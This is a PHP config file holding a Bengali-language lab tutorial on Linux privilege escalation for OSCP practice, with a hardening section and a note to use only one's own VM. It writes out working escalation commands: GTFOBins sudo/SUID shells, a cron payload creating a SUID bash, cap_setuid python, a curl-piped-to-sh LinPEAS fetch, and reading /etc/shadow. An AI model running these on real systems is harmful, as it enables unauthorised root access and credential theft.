<?php
return [
    'title'   => 'Cyber Security Lab 13: Linux Privilege Escalation – LinPEAS, sudo, SUID/GTFOBins, Cron ও Capabilities',
    'cat'     => 'security',
    'date'    => '2026-11-09',
    'level'   => 'Advanced',
    'time'    => '70 min lab',
    'image'   => '/images/blog/sec-lab-13-linux-privilege-escalation.svg',
    'summary' => 'www-data বা low-priv user থেকে root: LinPEAS enumeration, sudo misconfiguration (sudo -l, GTFOBins), SUID binary, writable cron job, capabilities, PATH hijacking, kernel exploit ও password reuse – প্রতিটার detection ও fix সহ। নিজের lab-এ।',
    'lab'     => <<<'LAB'
@overview
Lab 9/11-এ reverse shell প্রায়ই **www-data** বা সাধারণ user দেয়। OSCP-র অর্ধেক কাজ এখান থেকে **root** হওয়া। Linux privesc মূলত misconfiguration খোঁজা।

Vector | কী
sudo | NOPASSWD বা শোষণযোগ্য binary (GTFOBins)
SUID | root-owned SUID binary অপব্যবহার
Cron | root-এর cron যা writable script চালায়
Capabilities | cap_setuid ইত্যাদি
PATH hijack | relative path + writable dir
Kernel | outdated kernel exploit
Creds | reused password, config file

> warn: শুধু নিজের lab-এর VM-এ (Lab 5)।

@scenario
Lab 9/11-এ Metasploitable বা একটা Linux VM-এ www-data/low-priv shell। লক্ষ্য: enumeration করে একটা vector দিয়ে root হওয়া, তারপর fix।

@objectives
- Shell স্থিতিশীল করা (TTY)
- Manual enumeration ও LinPEAS
- sudo -l ও GTFOBins
- SUID exploitation
- Writable cron
- Capabilities ও PATH hijack
- Detection ও hardening

@requirements
- Lab 5-এর Linux VM, Lab 9/11-এর shell
- LinPEAS, GTFOBins (reference)

@topology
www-data shell → LinPEAS enum → vector → root। (উপরের diagram)

@table
Vector | find | exploit (GTFOBins)
sudo | sudo -l | sudo vim -c ':!/bin/sh'
SUID | find / -perm -4000 | /usr/bin/find . -exec /bin/sh \;
Cron | cat /etc/crontab | writable script-এ payload
Capabilities | getcap -r / | cap_setuid python
PATH | relative path in root script | malicious binary in writable PATH

@step Shell স্থিতিশীল ও enumeration
#purpose
Reverse shell প্রায়ই dumb; আগে TTY, তারপর enumerate।
#config
[[term title="Upgrade shell and basic enum"]]
$ python3 -c 'import pty;pty.spawn("/bin/bash")'
$ export TERM=xterm                 # Ctrl+Z, stty raw -echo; fg
$ id ; uname -a ; cat /etc/os-release
$ sudo -l
$ find / -perm -4000 -type f 2>/dev/null
$ cat /etc/crontab ; ls -la /etc/cron.*
$ getcap -r / 2>/dev/null
[[/term]]
#explain
Full TTY না হলে `sudo`, vim ইত্যাদি কাজ করে না। এই পাঁচটা command-ই privesc-এর ৮০ %।
#expected
sudo, SUID, cron, cap তথ্য।

@step LinPEAS
#purpose
সব vector স্বয়ংক্রিয়ভাবে।
#config
[[term title="Run LinPEAS"]]
$ curl http://192.168.56.10:8000/linpeas.sh | sh        # Kali-তে http.server থেকে
# বা wget, বা base64 transfer
[[/term]]
#explain
LinPEAS রঙ দিয়ে (লাল/হলুদ = ৯৫ %+ privesc সম্ভাবনা) দেখায়: sudo, SUID, writable file, cred, kernel। Output পড়া শিখুন, অন্ধভাবে নয়।
#expected
Highlighted vector।

@step sudo misconfiguration (GTFOBins)
#purpose
সবচেয়ে সাধারণ ও সহজ privesc।
#config
[[term title="sudo -l exploitation"]]
$ sudo -l
User www-data may run the following commands:
    (root) NOPASSWD: /usr/bin/vim
# GTFOBins থেকে vim-এর root shell:
$ sudo vim -c ':!/bin/sh'
# whoami → root
[[/term]]
#explain
- **GTFOBins** (gtfobins.github.io) প্রতিটা binary কীভাবে privesc/sudo-তে অপব্যবহার করা যায় তার reference।
- `(root) NOPASSWD: /usr/bin/find` → `sudo find . -exec /bin/sh \; -quit`।
- `(ALL) ALL` বা wildcard সবচেয়ে বিপজ্জনক।
#expected
Root shell (sudo vector থাকলে)।

@step SUID exploitation
#purpose
SUID binary root-এর অধিকারে চলে; শোষণযোগ্য হলে root।
#config
[[term title="SUID"]]
$ find / -perm -4000 -type f 2>/dev/null
/usr/bin/find
/usr/bin/nmap        # পুরনো interactive mode
# GTFOBins:
$ /usr/bin/find . -exec /bin/sh -p \; -quit
sh-4.2# id
uid=33 euid=0
[[/term]]
#explain
SUID বিট (`-perm -4000`) binary-কে owner (root)-এর অধিকারে চালায়। find, nmap, cp, bash, vim-এর মতো binary SUID থাকলে GTFOBins দিয়ে root। `-p` shell privilege রাখে।
#expected
Root/euid=0।

@step Writable cron ও capabilities
#purpose
আরও দুটো vector।
#config
[[term title="Cron and capabilities"]]
$ cat /etc/crontab
* * * * * root /usr/local/bin/backup.sh
$ ls -la /usr/local/bin/backup.sh       # www-data writable?
$ echo 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' >> /usr/local/bin/backup.sh
# ১ মিনিট পরে:
$ /tmp/rootbash -p
[[/term]]
[[term title="Capabilities"]]
$ getcap -r / 2>/dev/null
/usr/bin/python3.8 = cap_setuid+ep
$ /usr/bin/python3.8 -c 'import os; os.setuid(0); os.system("/bin/sh")'
[[/term]]
#explain
- Root-এর cron যদি writable script চালায়, সেখানে payload দিলে root হিসেবে চলবে।
- `cap_setuid` capability থাকা binary দিয়ে uid 0 নেওয়া যায় (SUID ছাড়াই)।
#expected
Root (cron বা cap vector থাকলে)।

@step Detection ও hardening (defence)
#purpose
বন্ধ করা।
#config
Vector | fix
sudo | NOPASSWD সীমিত, শোষণযোগ্য binary বাদ, secure_path
SUID | অপ্রয়োজনীয় SUID বিট সরান (`find / -perm -4000` audit)
Cron | script root-owned, 700 permission
Capabilities | অপ্রয়োজনীয় cap সরান
Kernel | patch/update
সব | least privilege, auditd/Sysmon-for-Linux → SIEM (Lab 17)
#explain
`auditd` ও file integrity monitoring (Lab 2-এর AIDE) এই পরিবর্তন ধরতে পারে। SUID binary-র list regular audit করুন।
#expected
Hardening ও audit তালিকা।

@verify
[[term title="Verify"]]
# whoami → root
# id → uid=0(root)
$ cat /etc/shadow | head        # proof (lab only)
[[/term]]
- www-data থেকে root হওয়া গেছে।
- Vector নথিভুক্ত।
- Fix জানা।

@trouble
Problem | Cause | Fix
sudo -l password চায় | NOPASSWD নেই | password জানলে দিন, নাহলে অন্য vector
find SUID কিছু নেই | hardened | sudo/cron/cap দেখুন
cron payload চলে না | writable নয় বা timing | permission, ১ মিনিট অপেক্ষা
TTY ছাড়া sudo fail | dumb shell | python pty, stty
LinPEAS transfer fail | network | base64, wget, scp

@summary
Shell স্থিতিশীল করে manual ও LinPEAS enumeration করলাম, sudo (GTFOBins), SUID, writable cron ও capabilities দিয়ে root হলাম এবং প্রতিটার detection ও hardening শিখলাম – OSCP Linux privesc-এর মূল, নিজের lab-এ।

@outcomes
- Linux privesc vector enumerate করতে পারবেন
- GTFOBins দিয়ে sudo/SUID exploit করবেন
- Cron ও capability vector বুঝবেন
- Privesc detect ও বন্ধ করতে পারবেন

@practice
1. GTFOBins থেকে ৫টা binary-র root technique মুখস্থ করুন।
2. Metasploitable-এ কয়টা SUID binary শোষণযোগ্য বের করুন।
3. নিজের VM-এ ইচ্ছাকৃত একটা misconfiguration বানিয়ে বন্ধু দিয়ে খুঁজতে দিন।

@seo
description: Cyber Security Lab 13 বাংলায়: Linux privilege escalation, LinPEAS, sudo GTFOBins, SUID binary, writable cron, capabilities, PATH hijack ও hardening – OSCP প্রস্তুতি নিজের lab-এ।
keywords: linux privilege escalation bangla, linpeas, GTFOBins, SUID exploit, sudo misconfiguration, cron privesc, capabilities, OSCP linux
LAB,
];
